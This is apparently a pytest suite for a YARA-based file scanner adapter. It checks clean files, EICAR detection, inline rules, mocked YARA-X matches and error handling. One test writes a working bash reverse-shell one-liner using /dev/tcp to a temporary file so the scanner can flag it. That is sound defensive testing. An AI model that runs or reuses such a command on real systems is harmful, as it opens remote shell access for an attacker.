"""Unit tests for YaraRuleScannerAdapter."""

from pathlib import Path
from unittest.mock import MagicMock

import pytest

from hexaqueue_scanner.adapters.yara import YaraRuleScannerAdapter
from hexaqueue_scanner.domain.config import YaraRuleConfig


@pytest.mark.asyncio
async def test_yara_ping() -> None:
    """Verify YARA engine ping returns True."""
    adapter = YaraRuleScannerAdapter()
    healthy = await adapter.ping()
    assert healthy is True


@pytest.mark.asyncio
async def test_yara_missing_file() -> None:
    """Verify scanning missing file reports FileNotFoundError."""
    adapter = YaraRuleScannerAdapter()
    res = await adapter.scan_file(Path("/tmp/not-found-yara-123.bin"))
    clean = res.is_clean
    assert clean is False
    has_err = "FileNotFoundError" in (res.threat_name or "")
    assert has_err is True


@pytest.mark.asyncio
async def test_yara_clean_file(tmp_path: Path) -> None:
    """Verify benign text file passes scan as clean."""
    clean_file = tmp_path / "hello.txt"
    clean_file.write_text("Standard clean python application content")

    adapter = YaraRuleScannerAdapter()
    res = await adapter.scan_file(clean_file)

    clean = res.is_clean
    assert clean is True
    threat = res.threat_name
    assert threat is None


@pytest.mark.asyncio
async def test_yara_eicar_signature_match(tmp_path: Path) -> None:
    """Verify built-in EICAR test string detection in fallback engine."""
    eicar_file = tmp_path / "eicar.txt"
    eicar_file.write_bytes(
        b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
    )

    adapter = YaraRuleScannerAdapter()
    res = await adapter.scan_file(eicar_file)

    clean = res.is_clean
    assert clean is False
    threat = res.threat_name
    assert threat == "Standard.EICAR.TestFile"


@pytest.mark.asyncio
async def test_yara_reverse_shell_match(tmp_path: Path) -> None:
    """Verify reverse shell heuristic pattern detection."""
    bad_script = tmp_path / "rev.sh"
    bad_script.write_bytes(b"#!/bin/bash\nbash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n")

    adapter = YaraRuleScannerAdapter()
    res = await adapter.scan_file(bad_script)

    clean = res.is_clean
    assert clean is False
    threat = res.threat_name
    assert threat == "Exploit.ReverseShell.DevTcp"


@pytest.mark.asyncio
async def test_yara_inline_rule_match(tmp_path: Path) -> None:
    """Verify inline regex pattern configuration matching."""
    cfg = YaraRuleConfig(
        inline_rules=[
            'rule custom { strings: $a = "CUSTOM_MALWARE_MARKER" condition: $a }'
        ]
    )
    adapter = YaraRuleScannerAdapter(config=cfg)

    test_file = tmp_path / "payload.bin"
    test_file.write_bytes(b"data with CUSTOM_MALWARE_MARKER embedded inside")

    res = await adapter.scan_file(test_file)
    clean = res.is_clean
    assert clean is False
    threat = res.threat_name
    assert threat is not None
    # Native yara-x reports the rule identifier; heuristic fallback reports the pattern.
    has_marker = "CUSTOM_MALWARE_MARKER" in threat or threat == "YaraRuleMatch: custom"
    assert has_marker is True


@pytest.mark.asyncio
async def test_yara_native_rules_mock(tmp_path: Path) -> None:
    """Verify YARA-X Scanner match evaluation logic."""
    test_file = tmp_path / "native.bin"
    test_file.write_bytes(b"sample")

    adapter = YaraRuleScannerAdapter()
    mock_yara_x = MagicMock()
    mock_scanner = MagicMock()
    mock_results = MagicMock()
    mock_match = MagicMock()
    mock_match.identifier = "Apt29_Trojan"
    mock_results.matching_rules = [mock_match]
    mock_scanner.scan_file.return_value = mock_results
    mock_yara_x.Scanner.return_value = mock_scanner

    adapter._yara_x_module = mock_yara_x
    adapter._compiled_yara_rules = object()

    res = await adapter.scan_file(test_file)
    clean = res.is_clean
    assert clean is False
    engine = res.scanner_engine
    assert engine == "YARA-X"
    threat = res.threat_name
    assert threat == "YaraRuleMatch: Apt29_Trojan"
    mock_scanner.set_timeout.assert_called()

    # Clean match case
    mock_results.matching_rules = []
    clean_res = await adapter.scan_file(test_file)
    assert clean_res.is_clean is True
    assert clean_res.scanner_engine == "YARA-X"
    assert clean_res.threat_name is None

    # Error case
    mock_scanner.scan_file.side_effect = RuntimeError("YARA-X match timeout")
    err_res = await adapter.scan_file(test_file)
    assert err_res.is_clean is False
    assert "YaraEvaluationError" in (err_res.threat_name or "")


def test_yara_initialization_with_mock_yara(tmp_path: Path) -> None:
    """Verify rules compilation when yara-x library is available."""
    from unittest.mock import patch

    rule_file = tmp_path / "rules.yar"
    rule_file.write_text(
        'rule f { strings: $a = "file" condition: $a }', encoding="utf-8"
    )

    mock_compiler = MagicMock()
    mock_compiler.build.return_value = "compiled_rules_handle"
    mock_yara_x = MagicMock()
    mock_yara_x.Compiler.return_value = mock_compiler

    # 1. Both inline and path
    cfg = YaraRuleConfig(
        inline_rules=['rule r { strings: $a = "test" condition: $a }'],
        rule_paths=[str(rule_file)],
    )
    with patch("importlib.import_module", return_value=mock_yara_x):
        adapter = YaraRuleScannerAdapter(config=cfg)
    assert adapter._compiled_yara_rules == "compiled_rules_handle"
    assert mock_compiler.add_source.call_count == 2
    assert mock_compiler.build.call_count == 1

    # 2. Only inline rules
    mock_compiler.reset_mock()
    cfg_inline = YaraRuleConfig(
        inline_rules=['rule r { strings: $a = "test" condition: $a }'],
        rule_paths=[],
    )
    with patch("importlib.import_module", return_value=mock_yara_x):
        adapter_inline = YaraRuleScannerAdapter(config=cfg_inline)
    assert adapter_inline._compiled_yara_rules == "compiled_rules_handle"
    assert mock_compiler.add_source.call_count == 1
    assert mock_compiler.build.call_count == 1

    # 3. Only rule paths
    mock_compiler.reset_mock()
    cfg_paths = YaraRuleConfig(
        inline_rules=[],
        rule_paths=[str(rule_file)],
    )
    with patch("importlib.import_module", return_value=mock_yara_x):
        adapter_paths = YaraRuleScannerAdapter(config=cfg_paths)
    assert adapter_paths._compiled_yara_rules == "compiled_rules_handle"
    assert mock_compiler.add_source.call_count == 1
    assert mock_compiler.build.call_count == 1

    # 4. Neither inline nor paths
    mock_compiler.reset_mock()
    cfg_empty = YaraRuleConfig(inline_rules=[], rule_paths=[])
    with patch("importlib.import_module", return_value=mock_yara_x):
        adapter_empty = YaraRuleScannerAdapter(config=cfg_empty)
    assert adapter_empty._compiled_yara_rules is None
    mock_compiler.build.assert_not_called()


def test_yara_initialization_when_yara_missing() -> None:
    """Verify rules compilation falls back cleanly when yara-x library is not installed."""
    from unittest.mock import patch

    cfg = YaraRuleConfig(
        inline_rules=['rule r { strings: $a = "test" condition: $a }'],
        rule_paths=["/etc/rules.yar"],
    )
    with patch(
        "importlib.import_module",
        side_effect=ModuleNotFoundError("No module named 'yara_x'"),
    ):
        adapter = YaraRuleScannerAdapter(config=cfg)
    assert adapter._compiled_yara_rules is None
    assert adapter._yara_x_module is None


@pytest.mark.asyncio
async def test_yara_file_read_error(tmp_path: Path) -> None:
    """Verify read errors during heuristic evaluation return FileReadError."""
    from unittest.mock import patch

    test_file = tmp_path / "locked.bin"
    test_file.write_bytes(b"content")

    adapter = YaraRuleScannerAdapter()
    with patch.object(Path, "read_bytes", side_effect=PermissionError("EACCES")):
        res = await adapter.scan_file(test_file)

    clean = res.is_clean
    assert clean is False
    has_err = "FileReadError" in (res.threat_name or "")
    assert has_err is True
